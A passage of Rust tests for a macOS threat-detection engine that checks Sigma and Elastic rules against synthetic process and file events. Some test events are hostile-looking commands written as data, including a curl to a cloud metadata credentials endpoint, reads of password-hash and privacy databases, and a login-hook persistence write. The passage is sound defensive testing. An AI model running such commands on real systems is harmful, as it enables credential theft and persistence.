            if has("startswith") {
                parts.0 = Some(chosen);
            } else if has("endswith") {
                parts.2 = Some(chosen);
            } else if has("contains") || has("re") {
                parts.1.push(chosen);
            } else {
                parts.3 = Some(chosen);
            }
        }
        let value = |field: &str| -> Option<String> {
            let (head, middle, tail, whole) = fields.get(field)?;
            if let Some(whole) = whole {
                return Some(whole.clone());
            }
            let middle = (!middle.is_empty()).then(|| middle.join(" "));
            let joined: Vec<String> = [head.clone(), middle, tail.clone()]
                .into_iter()
                .flatten()
                .collect();
            Some(joined.join(" "))
        };
        // Under SigmaHQ's names or under Elastic's, whichever the rule reads.
        let named = |name: Option<String>| name.map(|n| format!("/usr/bin/{n}"));
        let image = value("Image")
            .or_else(|| value("process.executable"))
            .or_else(|| named(value("process.name")))
            .unwrap_or_else(|| "/usr/bin/true".into());
        let mut args: Vec<String> = value("process.args")
            .map(|a| {
                a.split(['\0', ' '])
                    .filter(|a| !a.is_empty())
                    .map(str::to_string)
                    .collect()
            })
            .unwrap_or_default();
        args.extend(value("process.command_line"));
        if args.is_empty() {
            args.push(value("CommandLine").unwrap_or_else(|| "true".into()));
        }
        let start = parented(ProcessStart {
            executable: image.clone(),
            args,
            parent_executable: value("ParentImage")
                .or_else(|| value("process.parent.executable"))
                .or_else(|| named(value("process.parent.name"))),
            working_directory: value("process.working_directory"),
            user_id: value("user.id").and_then(|u| u.parse().ok()),
            // A responsible process no rule excludes, so a rule that reads the effective parent
            // only to exclude meets starts it matches; the rules' own values for it are the ones
            // they exclude.
            responsible_program: Some("/Applications/Example.app/Contents/MacOS/Example".into()),
            ..ProcessStart::default()
        });
        let path = value("TargetFilename")
            .or_else(|| value("file.path"))
            .or_else(|| value("file.name").map(|n| format!("/private/tmp/{n}")))
            .unwrap_or_else(|| "/private/tmp/x".into());
        let path = match value("file.extension") {
            Some(e) => format!("{path}.{e}"),
            None => path,
        };
        (start, file(&image, &path, None))
    }

    /// Starts and file events made from the shipped rules' own values: for each map of each
    /// selection, one per value; and for each rule, ones that meet every selection not named as
    /// a filter at once, as most conditions ask. So every rule meets events it matches or
    /// nearly matches: starts from the rules for program starts, file events from the rules
    /// for file events.
    fn starts_from_rules() -> (Vec<ProcessStart>, Vec<FileEvent>) {
        let widest = |map: &serde_norway::Mapping| {
            map.values()
                .map(|v| v.as_sequence().map_or(1, Vec::len))
                .max()
                .unwrap_or(1)
        };
        let (mut all_starts, mut all_files) = (Vec::new(), Vec::new());
        // A sequence's steps each, as a rule over one event; its correlation has no detection.
        for (_, text) in SOURCES.iter().flat_map(|s| s.files) {
            for yaml in documents(text) {
                let Some(detection) = yaml["detection"].as_mapping() else {
                    continue;
                };
                let mut starts = Vec::new();
                let mut together: Vec<Vec<&serde_norway::Mapping>> = Vec::new();
                for (name, selection) in detection {
                    let Some(name) = name.as_str().filter(|n| *n != "condition") else {
                        continue;
                    };
                    let maps: Vec<&serde_norway::Mapping> = match selection {
                        Value::Mapping(m) => vec![m],
                        Value::Sequence(items) => {
                            items.iter().filter_map(Value::as_mapping).collect()
                        }
                        _ => vec![],
                    };
                    for map in &maps {
                        starts.extend((0..widest(map)).map(|k| start_from_maps(&[map], k)));
                    }
                    if !name.starts_with("filter") && !maps.is_empty() {
                        together.push(maps);
                    }
                }
                let rounds = together.iter().flatten().map(|m| widest(m)).max();
                for k in 0..rounds.unwrap_or(0) {
                    let maps: Vec<&serde_norway::Mapping> =
                        together.iter().map(|maps| maps[k % maps.len()]).collect();
                    starts.push(start_from_maps(&maps, k));
                }
                let (s, f): (Vec<_>, Vec<_>) = starts.into_iter().unzip();
                if yaml["logsource"]["category"].as_str() == Some(FILE_CATEGORY) {
                    all_files.extend(f);
                } else {
                    all_starts.extend(s);
                }
            }
        }
        (all_starts, all_files)
    }

    /// A start with each of its texts changed the same way.
    fn changed(s: &ProcessStart, f: impl Fn(&str) -> String) -> ProcessStart {
        parented(ProcessStart {
            executable: f(&s.executable),
            args: s.args.iter().map(|a| f(a)).collect(),
            parent_executable: s.parent_executable.as_deref().map(&f),
            ..s.clone()
        })
    }

    /// A start with one field, by its place in `FIELDS`, changed.
    fn one_field(s: &ProcessStart, field: usize, f: impl Fn(&str) -> String) -> ProcessStart {
        let mut s = s.clone();
        match field {
            0 => s.executable = f(&s.executable),
            1 => s.args = vec![f(&s.args.join(" "))],
            _ => s.parent_executable = s.parent_executable.as_deref().map(f),
        }
        parented(s)
    }

    /// The same start written so that folding case is put to the test: in capitals; with the
    /// Kelvin sign, which folds to `k`; with `İ`, which folds to two characters; with the long
    /// s, which folds to itself; with a final sigma; one character short; with no parent and no
    /// arguments; with no texts at all. And with something before or after one field, so that
    /// where a text must stand is put to the test.
    fn variants(s: &ProcessStart) -> Vec<ProcessStart> {
        let mut no_parent = s.clone();
        no_parent.parent_executable = None;
        let no_parent = parented(no_parent);
        let mut no_args = s.clone();
        no_args.args.clear();
        let around = (0..FIELDS.len()).flat_map(|field| {
            [
                one_field(s, field, |t| format!("z {t}")),
                one_field(s, field, |t| format!("{t} z")),
            ]
        });
        around
            .chain([
                s.clone(),
                changed(s, str::to_uppercase),
                changed(s, |t| t.replace(['k', 'K'], "\u{212A}")),
                changed(s, |t| t.replace(['i', 'I'], "\u{130}")),
                changed(s, |t| t.replace('s', "\u{17F}")),
                changed(s, |t| format!("{t} ΟΔΟΣ")),
                changed(s, |t| {
                    let mut t = t.to_string();
                    t.pop();
                    t
                }),
                no_parent,
                no_args,
                changed(s, |_| String::new()),
            ])
            .collect()
    }

    /// The same file event written so that folding case and where a text stands are put to the
    /// test, each field on its own and both at once, and with the path through and around
    /// macOS's links into `/private`.
    fn file_variants(f: &FileEvent) -> Vec<FileEvent> {
        let both = |g: &dyn Fn(&str) -> String| FileEvent {
            path: g(&f.path),
            executable: g(&f.executable),
            ..f.clone()
        };
        let path = |p: String| FileEvent {
            path: p,
            ..f.clone()
        };
        let image = |e: String| FileEvent {
            executable: e,
            ..f.clone()
        };
        let short = |t: &str| {
            let mut t = t.to_string();
            t.pop();
            t
        };
        vec![
            f.clone(),
            path(format!("z {}", f.path)),
            path(format!("{} z", f.path)),
            path(format!("/private{}", f.path)),
            path(f.path.trim_start_matches("/private").to_string()),
            image(format!("z {}", f.executable)),
            image(format!("{} z", f.executable)),
            both(&str::to_uppercase),
            both(&|t| t.replace(['k', 'K'], "\u{212A}")),
            both(&|t| t.replace(['i', 'I'], "\u{130}")),
            both(&|t| t.replace('s', "\u{17F}")),
            both(&short),
            both(&|_| String::new()),
        ]
    }

    /// The fast path is the evaluator's answer, not an estimate of it: for every shipped rule
    /// and every event below, `evaluate`, which asks only the rules of its kind whose texts an
    /// event holds, gives the same matches in the same order as `evaluate_each`, which asks
    /// every rule of its kind. The events are made from each rule's own values, so that every
    /// rule meets events it matches, with their samples, the drills, and the same in every
    /// variant `variants` and `file_variants` make; a few are padded to long lines.
    #[test]
    fn asking_only_the_rules_a_start_can_match_gives_the_same_matches() {
        let rules = Rules::shipped();
        assert!(
            rules.layouts.iter().all(|l| l.texts().is_some()),
            "the texts' automata were built"
        );
        let (mut base, mut files) = starts_from_rules();
        for (_, hit, miss) in high_samples() {
            base.push(hit);
            base.push(miss);
        }
        for (_, hit, miss) in file_high_samples() {
            files.push(hit);
            files.push(miss);
        }
        // A rule whose value is a regular expression meets a path it matches only when one is
        // written for it: the `.pth` rule.
        files.push(file(
            "/usr/bin/python3",
            "/Library/Frameworks/Python.framework/Versions/3.12/lib/python3.12/site-packages/x.pth",
            None,
        ));
        for (_, image, args) in DRILL {
            base.push(parented(drill_start(image, args)));
        }
        // Translated rules whose values alone make no event they match: several selections on
        // one field, a regular expression, a field that must be there.
        let app = "/Applications/Example.app/Contents/MacOS/Example";
        let translated: [(&str, &[&str], &str); 13] = [
            (
                "/usr/bin/curl",
                &[
                    "curl",
                    "-L",
                    "https://drive.google.com/uc?export=download&confirm=no_antivirus&id=x",
                ],
                "/bin/zsh",
            ),
            (
                "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
                &[
                    "Google Chrome",
                    "--remote-debugging-port=9222",
                    "--user-data-dir=/tmp/p",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/curl",
                &[
                    "curl",
                    "http://169.254.169.254/latest/meta-data/iam/security-credentials/role",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/defaults",
                &[
                    "defaults",
                    "read",
                    "/var/db/dslocal/nodes/Default/users/x.plist",
                    "ShadowHashData",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/defaults",
                &[
                    "defaults",
                    "write",
                    "/Library/Preferences/com.apple.SoftwareUpdate.plist",
                    "AutomaticDownload",
                    "-bool",
                    "false",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/sqlite3",
                &[
                    "sqlite3",
                    "/Users/example/Library/Application Support/com.apple.TCC/TCC.db",
                    "select 1",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/defaults",
                &[
                    "defaults",
                    "write",
                    "com.apple.Safari",
                    "IncludeDevelopMenu",
                    "-bool",
                    "true",
                ],
                "/bin/zsh",
            ),
            (
                "/bin/sh",
                &["sh", "-c", "csrutil status | grep enabled"],
                app,
            ),
            (
                app,
                &["Example", "-e", "const cp = require('child_process')"],
                "/sbin/launchd",
            ),
            (
                "/sbin/mount_smbfs",
                &["mount_smbfs", "//user@server/share", "/Volumes/share"],
                "/bin/zsh",
            ),
            (
                "/usr/sbin/networksetup",
                &["networksetup", "-connectpppoeservice", "Office"],
                "/bin/zsh",
            ),
            (
                "/usr/bin/defaults",
                &[
                    "defaults",
                    "write",
                    "com.apple.loginwindow",
                    "LoginHook",
                    "/Users/example/hook.sh",
                ],
                "/bin/zsh",
            ),
            (
                "/usr/bin/scp",
                &[
                    "scp",
                    "-o",
                    "StrictHostKeyChecking=no",
                    "/tmp/x",
                    "user@localhost:/tmp/y",
                ],
                "/bin/zsh",
            ),
        ];
        for (image, args, parent) in translated {
            base.push(start(image, args, parent));
        }
        // Elastic's rules of both sets meet the kept samples they match, the reference's events:
        // a rule that reads a parent's arguments meets only a start that names them.
        let behaviour = include_str!("../tests/elastic-behaviour/samples.jsonl").lines();
        for line in behaviour.chain(include_str!("../tests/elastic/samples.jsonl").lines()) {
            let sample: Json = serde_json::from_str(line).unwrap();
            if sample["matches"].as_array().is_some_and(Vec::is_empty) {
                continue;
            }
            match Sample::of(&sample["event"]) {
                Sample::Start(s) => base.push(s),
                Sample::File(f) => files.push(f),
            }
        }
        let mut grep = start(
            "/usr/bin/grep",
            &["grep", "-i", "vmware", "Manufacturer"],
            "/bin/zsh",
        );
        grep.user_id = Some(501);
        base.push(grep);
        // A program run as root by an updater's privileged helper.
        let mut helper = start(
            "/bin/sh",
            &["sh", "-c", "true"],
            "/Library/PrivilegedHelperTools/com.adobe.ARMDC.SMJobBlessHelper",
        );
        helper.user_id = Some(0);
        base.push(helper);
        files.push(file(
            "/Users/example/.local/bin/claude",
            "/Users/example/.zshrc",
            None,
        ));
        files.push(file(
            "/usr/bin/java",
            "/opt/papercut/server/lib/Udx.class",
            None,
        ));
        files.push(file(
            "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word",
            "/Users/example/Library/Containers/com.microsoft.Word/Data/~$x.zip",
            Some("/Users/example/Library/Containers/com.microsoft.Word/Data/x.tmp"),
        ));
        // The program starts the event level's own tests write to the log.
        let logged: [(&str, &str, &[&str]); 7] = [
            (
                "/bin/sh",
                "/bin/dd",
                &["dd", "if=/dev/zero", "bs=1", "count=9"],
            ),
            ("/bin/zsh", "/bin/dd", &["dd", "if=a", "of=b"]),
            (
                "/bin/zsh",
                "/usr/bin/sw_vers",
                &["sw_vers", "-productVersion", "m"],
            ),
            ("/bin/zsh", "/usr/bin/base64", &["base64", "-d", "in.txt"]),
            ("/bin/zsh", "/usr/bin/split", &["split", "big.bin"]),
            ("/bin/zsh", "/usr/bin/git", &["git", "status", "--short"]),
            ("/bin/zsh", "/usr/bin/curl", &["curl", "-u", "m"]),
        ];
        for (parent, image, args) in logged {
            base.push(start(image, args, parent));
        }
        let long = "a".repeat(4096);
        let padded: Vec<ProcessStart> = high_samples()
            .into_iter()
            .map(|(_, hit, _)| changed(&hit, |t| format!("{long} {t} {long}")))
            .collect();
        // A sample's responsible process tells it apart from a start made from a rule's values.
        let mut seen = BTreeSet::new();
        base.retain(|s| {
            seen.insert((
                s.executable.clone(),
                s.args.clone(),
                s.parent_executable.clone(),
                s.parent_seen.as_deref().and_then(|p| p.args.clone()),
                s.responsible_program.clone(),
            ))
        });
        let mut seen = BTreeSet::new();
        files.retain(|f| seen.insert((f.path.clone(), f.executable.clone())));
        let own = concat!(
            include_str!("../rules/immunity/launch_item_registered.fires.jsonl"),
            include_str!("../rules/immunity/ssh_sign_in_accepted.fires.jsonl"),
            include_str!("../rules/immunity/ssh_sign_in_refused.fires.jsonl"),
        );
        for line in own.lines() {
            let Ok(crate::events::Line::File { event: Some(e), .. }) =
                crate::events::line(line.as_bytes())
            else {
                panic!("not a file event: {line}");
            };
            files.push(*e);
        }
        let corpus: Vec<ProcessStart> = base.iter().flat_map(variants).chain(padded).collect();
        let file_corpus: Vec<FileEvent> = files.iter().flat_map(file_variants).collect();

        // Both ways of asking, over the events in parts on every core: asking every rule is
        // what takes the time. Returns how many matches, and the rules that matched.
        let threads = std::thread::available_parallelism().map_or(4, |n| n.get());
        let same = |events: Vec<Subject>| -> (usize, BTreeSet<&'static str>) {
            let part = events.len().div_ceil(threads).max(1);
            std::thread::scope(|scope| {
                let parts: Vec<_> = events
                    .chunks(part)
                    .map(|events| {
                        scope.spawn(move || {
                            let mut matched = (0, BTreeSet::new());
                            for &s in events {
                                let fast: Vec<&str> =
                                    rules.evaluate(s).iter().map(|m| m.file).collect();
                                let each: Vec<&'static str> =
                                    rules.evaluate_each(s).iter().map(|m| m.file).collect();
                                assert_eq!(fast, each, "{s:?}");
                                matched.0 += each.len();
                                matched.1.extend(each);
                            }
                            matched
                        })
                    })
                    .collect();
                parts.into_iter().map(|p| p.join().unwrap()).fold(
                    (0, BTreeSet::new()),
                    |(n, mut all), (m, files)| {
                        all.extend(files);
                        (n + m, all)
                    },
                )
            })
        };
        let (matched, mut rules_matched) = same(corpus.iter().map(Subject::Start).collect());
        let (file_matched, file_rules) = same(file_corpus.iter().map(Subject::File).collect());
        rules_matched.extend(file_rules);
        // The corpus has teeth: every rule over one event that is evaluated meets an event it
        // matches. A sequence matches no single event; its samples hold it
        // (`sequences_complete_as_the_model_said`).
        let unmatched: Vec<&str> = rules
            .rules
            .iter()
            .filter(|l| !matches!(l.placement, Placement::NotEvaluated(_)) && l.sequence.is_none())
            .map(|l| l.file)
            .filter(|f| !rules_matched.contains(f))
            .collect();
        // Guard against mostly misses: a fifth allows for signer rules left unjudged without the parent's line.
        assert!(matched > corpus.len() / 5, "{matched} of {}", corpus.len());
        assert!(
            file_matched > file_corpus.len() / 8,
            "{file_matched} of {}",
            file_corpus.len()
        );
        assert_eq!(unmatched, Vec::<&str>::new());
    }

    /// Asking only the rules whose texts a start holds is what lets the watcher keep up with a
    /// Mac that builds, where most starts match nothing: an ordinary start asks no rule, and
    /// the drill asks its own and few others.
    #[test]
    fn a_start_asks_only_the_rules_whose_texts_it_holds() {
        let rules = Rules::shipped();
        let asked = |s: &ProcessStart| -> Vec<&str> { asked_of(rules, s) };
        // A rule and three steps of two behaviour sequences hold no text and are asked about
        // every start: Keychain CommandLine Interaction via Unsigned or Untrusted Process and the
        // first step of Suspicious Electron Command Execution have a regular expression as an
        // alternative, and its second and the second of Execution of a File Dropped by OpenSSL
        // take any program.
        let always = [
            "macos/credential_access_credentials_keychains.yml",
            "macos/defense_evasion_execution_of_a_file_dropped_by_openssl.yml",
            "macos/execution_suspicious_electron_command_execution.yml",
            "macos/execution_suspicious_electron_command_execution.yml",
        ];
        let git = start("/usr/bin/git", &["git", "status", "--short"], "/bin/zsh");
        assert_eq!(asked(&git), always);
        let compile = start(
            "/usr/bin/clang",
            &["clang", "-O2", "-c", "src/file1.c", "-o", "obj/file1.o"],
            "/bin/zsh",
        );
        assert_eq!(asked(&compile), always);
        let (_, image, args) = DRILL[0];
        let dd = asked(&drill_start(image, args));
        assert!(dd.contains(&by_id(rules, BINARY_PADDING).file), "{dd:?}");
        assert!(dd.len() <= 3 + always.len(), "{dd:?}");
    }

    /// Case is folded one character at a time, as the evaluator folds it, not as a word is
    /// lower-cased: a capital sigma at the end of a word is a small sigma, not a final one.
    #[test]
    fn case_is_folded_one_character_at_a_time() {
        let rules = Rules::load(&[(
            "invented/sigma.yml",
            invented(
                "    selection:\n        CommandLine|contains: 'οσ'\n    condition: selection\n",
            ),
        )]);
        let s = start("/bin/echo", &["echo", "ΟΣ"], "/bin/zsh");
        assert_eq!(rules.evaluate(&s).len(), 1);
        assert_eq!(rules.evaluate_each(&s).len(), 1);
    }

    /// A condition is read for what it needs only where it is read exactly as the evaluator
    /// reads it; anything else, and whatever stands under `not`, needs nothing, so that the
    /// rule is always asked.
    #[test]
    fn a_condition_not_read_exactly_needs_nothing() {
        // `a` needs its text within the image, numbered 0, and at its end, 1; `b` its text
        // within the command line, 2; `c` names a field a start does not give, so it never
        // matches.
        let rules = |condition: &str| {
            Rules::load(&[(
                "invented/condition.yml",
                invented(&format!(
                    "    selection_a:\n        Image|endswith: '/aaa'\n    \
                     selection_b:\n        CommandLine|contains: 'bbb'\n    \
                     selection_c:\n        OriginalFileName: 'ccc'\n    \
                     condition: {condition}\n"
                )),
            )])
        };
        let need = |condition: &str| rules(condition).rules[0].need.clone();
        let a = Need::All(vec![Need::Holds(0), Need::Holds(1)]);
        let b = Need::Holds(2);
        for (condition, needs) in [
            ("selection_a", a.clone()),
            (
                "selection_a AND selection_b",
                Need::All(vec![a.clone(), b.clone()]),
            ),
            (
                "selection_a and selection_b",
                Need::All(vec![a.clone(), b.clone()]),
            ),
            ("selection_a or selection_c", a.clone()),
            ("selection_c", Need::Never),
            ("selection_a and selection_c", Need::Never),
            ("selection_a and not selection_b", a.clone()),
            ("1 of selection_*", Need::OneOf(vec![a.clone(), b.clone()])),
            ("1 of selection_a*", a.clone()),
            ("1 of *_a", a.clone()),
            ("all of selection_a*", a.clone()),
            ("ALL of them", Need::Never),
            ("1 OF them", Need::OneOf(vec![a.clone(), b.clone()])),
        ] {
            assert_eq!(need(condition), needs, "{condition}");
        }
        for condition in [
            "not selection_a",
            "selection_a or not selection_b",
            "selection_a and selection_b)",
            "1 of selection_?",
            "all of sel*_a*",
        ] {
            assert_eq!(need(condition), Need::Any, "{condition}");
        }
        // `and` binds closer than `or`, on either side.
        for condition in [
            "selection_a or selection_b and selection_a",
            "selection_a and selection_b or selection_b",
        ] {
            assert!(matches!(need(condition), Need::OneOf(_)), "{condition}");
        }
        // A selection may be called `1`, and then `1` without `of` is that selection.
        let named_one = Rules::load(&[(
            "invented/one.yml",
            invented(
                "    '1':\n        Image|endswith: '/one'\n    \
                 selection_a:\n        Image|endswith: '/aaa'\n    \
                 condition: 1 or selection_a\n",
            ),
        )]);
        let one = start("/bin/one", &["one"], "/bin/sh");
        assert_eq!(named_one.evaluate_each(&one).len(), 1);
        assert_eq!(named_one.rules[0].need, Need::Any);
    }

    /// A rule is asked only when its texts stand where they must: a value's first run at the
    /// start of the field unless something may stand before it, its last run at the end unless
    /// something may stand after it, its longest run anywhere; under `all`, every value's. A
    /// value of wildcards alone, or one that is not a string, wants no text, and its rule is
    /// asked. Where a rule is not asked, the evaluator finds no match.
    #[test]
    fn a_rule_is_asked_when_its_texts_stand_where_they_must() {
        let load = |detection: &str| {
            Rules::load(&[(
                "invented/values.yml",
                invented(&format!(
                    "    selection:\n{detection}    condition: selection\n"
                )),
            )])
        };
        let ask = |detection: &str, image: &str, command_line: &str| -> bool {
            let rules = load(detection);
            let s = start(image, &[command_line], "/bin/sh");
            let asked = !asked_of(&rules, &s).is_empty();
            assert!(asked || rules.evaluate_each(&s).is_empty(), "{detection}");
            asked
        };
        let begins = "        CommandLine|startswith: 'ab*cde'\n";
        assert!(ask(begins, "/bin/x", "ab cde"));
        assert!(ask(begins, "/bin/x", "ab cde z"));
        assert!(!ask(begins, "/bin/x", "z ab cde"));
        assert!(!ask(begins, "/bin/x", "ab cd"));
        let ends = "        Image|endswith: '/xyz'\n";
        assert!(ask(ends, "/bin/xyz", "x"));
        assert!(!ask(ends, "/bin/xyz2", "x"));
        let every = "        CommandLine|contains|all:\n            - 'xyz'\n            - 'uvw'\n";
        assert!(ask(every, "/bin/x", "uvw xyz"));
        assert!(!ask(every, "/bin/x", "xyz"));
        for anything in ["        CommandLine|contains: '*'\n", "        Image: 1\n"] {
            assert!(ask(anything, "/bin/x", "z"), "{anything}");
        }
        let wildcards = load("        CommandLine|contains: '*?'\n");
        assert_eq!(wildcards.layouts[0].texts().map(|t| t.count), Some(0));
    }

    /// What keeps the rules of Immunity Core's own among `files`, a folder's files by their names,
    /// from being shipped, one line each; none when every one may be. Each `<name>.yml` is read
    /// as a rule of `IMMUNITY` through the loader every set goes through, and has two samples
    /// beside it, lines the collector writes: `<name>.fires.jsonl`, each line of which it must
    /// match, and `<name>.silent.jsonl`, each line of which, of its kind, it must not. A rule
    /// must be evaluated in full on the fields the collector gives: one the evaluator cannot
    /// judge would be shipped as "not evaluated". A file that is none of these, or the
    /// folder's `README.md`, is refused too.
    fn own_rules_refused(files: &BTreeMap<String, String>) -> Vec<String> {
        let mut refused = Vec::new();
        let leak = |s: &str| -> &'static str { Box::leak(s.to_string().into_boxed_str()) };
        for name in files.keys() {
            let of_a_rule = [".fires.jsonl", ".silent.jsonl"].iter().any(|end| {
                name.strip_suffix(end)
                    .is_some_and(|base| files.contains_key(&format!("{base}.yml")))
            });
            if !(name.ends_with(".yml") || of_a_rule || name == "README.md") {
                refused.push(format!(
                    "{name}: neither a rule, a rule's sample nor README.md"
                ));
            }
        }
        for file in files.keys().filter(|f| f.ends_with(".yml")) {
            let base = file.trim_end_matches(".yml");
            let loaded = Rules::load_as(&IMMUNITY, &[(leak(file), leak(&files[file]))]);
            let l = &loaded.rules[0];
            let (Some(meta), Some(kind)) = (l.meta.as_ref(), l.kind) else {
                refused.push(format!(
                    "{file}: not read as a rule of events: {:?}",
                    l.placement
                ));
                continue;
            };
            if l.placement != Placement::Evaluated {
                refused.push(format!("{file}: not evaluated in full: {:?}", l.placement));
                continue;
            }
            for (end, must_match) in [(".fires.jsonl", true), (".silent.jsonl", false)] {
                let sample = format!("{base}{end}");
                let Some(text) = files.get(&sample) else {
                    refused.push(format!("{file}: no sample {sample}"));
                    continue;
                };
                let lines: Vec<&str> = text.lines().filter(|l| !l.trim().is_empty()).collect();
                if lines.is_empty() {
                    refused.push(format!("{sample}: no line"));
                }
                for line in lines {
                    let matched = match crate::events::line(line.as_bytes()) {
                        Ok(crate::events::Line::Exec { start, .. }) if kind == Kind::Process => {
                            loaded.evaluate(&*start)
                        }
                        Ok(crate::events::Line::File {
                            event: Some(event), ..
                        }) if kind == Kind::File => loaded.evaluate(&*event),
                        other => {
                            refused.push(format!(
                                "{sample}: not a line of {} as the collector writes it: {other:?}",
                                kind.category()
                            ));
                            continue;
                        }
                    };
                    let did = matched.iter().any(|m| m.meta.name == meta.name);
                    if did != must_match {
                        let said = if must_match {
                            "does not match"
                        } else {
                            "matches"
                        };
                        refused.push(format!("{sample}: {} {said} {line}", meta.name));
                    }
                }
            }
        }
        refused
    }

    /// The files of a folder of the repository by their names, as `own_rules_refused` takes
    /// them.
    fn folder(rel: &str) -> BTreeMap<String, String> {
        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(rel);
        std::fs::read_dir(&dir)
            .unwrap_or_else(|e| panic!("{rel}: {e}"))
            .map(|e| {
                let path = e.unwrap().path();
                let name = path.file_name().unwrap().to_str().unwrap().to_string();
                (name, std::fs::read_to_string(&path).unwrap())
            })
            .collect()
    }

    /// A rule of Immunity Core's own is shipped only with an event it must match and one of its kind
    /// it must not, as lines the collector writes, and only when it is evaluated in full: the
    /// folder `rules/immunity/` is held to that, and so is the invented rule in
    /// `tests/immunity-rules/`, which proves the check and is never shipped. A rule there is read
    /// by the one loader, named `immunity:<id>`, and one of level high raises a finding as a
    /// published rule of that level does.
    #[test]
    fn a_rule_of_immunity_s_own_is_shipped_only_evaluated_in_full_and_with_two_samples_that_behave()
    {
        let shipped = folder(IMMUNITY.folder);
        assert!(shipped.contains_key("README.md"));
        assert_eq!(own_rules_refused(&shipped), Vec::<String>::new());
        let fixture = folder("tests/immunity-rules");
        assert_eq!(own_rules_refused(&fixture), Vec::<String>::new());

        const RULE: &str = "invented_tool_x_flag.yml";
        const FIRES: &str = "invented_tool_x_flag.fires.jsonl";
        const SILENT: &str = "invented_tool_x_flag.silent.jsonl";
        let leak = |s: &str| -> &'static str { Box::leak(s.to_string().into_boxed_str()) };
        let rules = Rules::load_as(&IMMUNITY, &[(RULE, leak(&fixture[RULE]))]);
        let meta = rules.rules[0].meta.as_ref().unwrap();
        assert_eq!(meta.name, format!("immunity:{}", meta.id));
        assert_eq!((meta.level, meta.raises()), (Some(Level::High), true));
        // Listed with its set, which records no commit: it came with this version.
        let listed = "1 from Immunity Core's own rules with this version, all shipped";
        assert!(
            rules.sources_said().contains(listed),
            "{}",
            rules.sources_said()
        );
        let text = crate::lists::rules(&rules.message(None), false, &crate::screen::Screen::pipe());
        assert!(
            text.starts_with("Immunity Core evaluates 1 rule in full")
                && text.contains("\n  Immunity Core's own rules ")
                && text.contains("Not evaluated"),
            "{text}"
        );

        // What the check refuses, each made from the fixture by one change.
        let with = |name: &str, text: Option<&str>| {
            let mut files = fixture.clone();
            match text {
                Some(t) => files.insert(name.to_string(), t.to_string()),
                None => files.remove(name),
            };
            own_rules_refused(&files)
        };
        let one = |refused: Vec<String>, said: &str| {
            assert!(
                refused.len() == 1 && refused[0].contains(said),
                "{said}: {refused:?}"
            );
        };
        one(
            with(SILENT, None),
            "no sample invented_tool_x_flag.silent.jsonl",
        );
        one(
            with(FIRES, None),
            "no sample invented_tool_x_flag.fires.jsonl",
        );
        one(with(FIRES, Some(&fixture[SILENT])), "does not match");
        one(with(SILENT, Some(&fixture[FIRES])), "matches");
        one(with(FIRES, Some("\n")), "no line");
        one(
            with(SILENT, Some("{\"invented\": true}\n")),
            "not a line of process_creation",
        );
        // A field the collector does not give: the rule would judge nothing.
        let needs = fixture[RULE].replace("CommandLine|contains", "CurrentDirectory|contains");
        one(with(RULE, Some(&needs)), "not evaluated in full");
        // A rule of Immunity Core's own states its level, as a rule of any set that states levels.
        let no_level: String = fixture[RULE]
            .lines()
            .filter(|l| !l.starts_with("level:"))
            .map(|l| format!("{l}\n"))
            .collect();
        one(with(RULE, Some(&no_level)), "not read as a rule of events");
        one(with("notes.txt", Some("x")), "notes.txt: neither");
    }

    /// Negated selections' needles are pruned from the prefilter, fields with no live needle are
    /// absent from `Texts::active`, and exact-literal patterns are indexed in `FieldTexts::exact`
    /// rather than scanned as prefix/suffix/within needles.
    #[test]
    fn dead_needles_are_pruned_and_exact_literals_use_exact_lookup() {
        let rules = Rules::load(&[(
            "invented/pruned.yml",
            invented(
                "    selection_a:\n        Image: '/usr/bin/curl'\n    \
                 selection_b:\n        CommandLine|contains: 'ignored_negated'\n    \
                 condition: selection_a and not selection_b\n",
            ),
        )]);
        let layout = &rules.layouts[0];
        let texts = layout.texts().unwrap();
        let image = layout.field(Kind::Process, "Image").unwrap();
        let cmd = layout.field(Kind::Process, "CommandLine").unwrap();
        // Only the exact literal for Image survives; CommandLine's negated needle is pruned.
        assert_eq!(texts.count, 1);
        assert_eq!(texts.active[Kind::Process.index()], vec![image]);
        assert!(!texts.active[Kind::Process.index()].contains(&cmd));
        assert!(texts.fields[image].exact.contains_key("/usr/bin/curl"));
        assert!(texts.fields[image].within.is_none());
        assert!(texts.fields[image].ends.is_empty());
        assert!(texts.fields[cmd].within.is_none());

        let hit = start("/usr/bin/CURL", &["curl", "x"], "/bin/zsh");
        assert_eq!(rules.evaluate(&hit).len(), 1);
        let longer = start("/usr/bin/curl2", &["curl2", "x"], "/bin/zsh");
        assert!(asked_of(&rules, &longer).is_empty());
        let prefixed = start("/opt/usr/bin/curl", &["curl", "x"], "/bin/zsh");
        assert!(asked_of(&rules, &prefixed).is_empty());
    }

    /// `Layout::event_for` inserts only the fields in the requested bitmask, so asking a small
    /// set of rules never pays to populate unrelated fields of the schema.
    #[test]
    fn event_for_populates_only_the_requested_fields() {
        let rules = Rules::load_as(
            &ELASTIC,
            &[
                (
                    "by_name.yml",
                    translated(
                        "  s1: {\"process.name\": [\"curl\"]}\n  condition: s1\n",
                        CATEGORY,
                        "",
                    ),
                ),
                (
                    "by_exec.yml",
                    translated(
                        "  s1: {\"process.executable\": [\"/usr/bin/curl\"]}\n  condition: s1\n",
                        CATEGORY,
                        "",
                    ),
                ),
            ],
        );
        let layout = &rules.layouts[0];
        let name_idx = layout.field(Kind::Process, "process.name").unwrap();
        let s = start("/usr/bin/curl", &["curl", "-s"], "/bin/zsh");
        let mut form = layout.eval_start(&s);
        let event = layout.event_for(Kind::Process, &mut form, 1u64 << name_idx);
        assert!(rules.rules[0].rule.as_ref().unwrap().is_match(&event));
        assert!(!rules.rules[1].rule.as_ref().unwrap().is_match(&event));

        // A `fieldref` modifier populates all fields so the referenced target operand is present.
        let fieldref = Rules::load(&[(
            "invented/fieldref.yml",
            invented("    sel:\n        Image|fieldref: CommandLine\n    condition: sel\n"),
        )]);
        let same = start("/tmp/demo", &["/tmp/demo"], "/bin/zsh");
        assert_eq!(fieldref.judge(&same).matched.len(), 1);
    }

    #[test]
    fn judge_start_loads_parent_args_only_when_readable_and_needed() {
        let elastic = Rules::load_as(
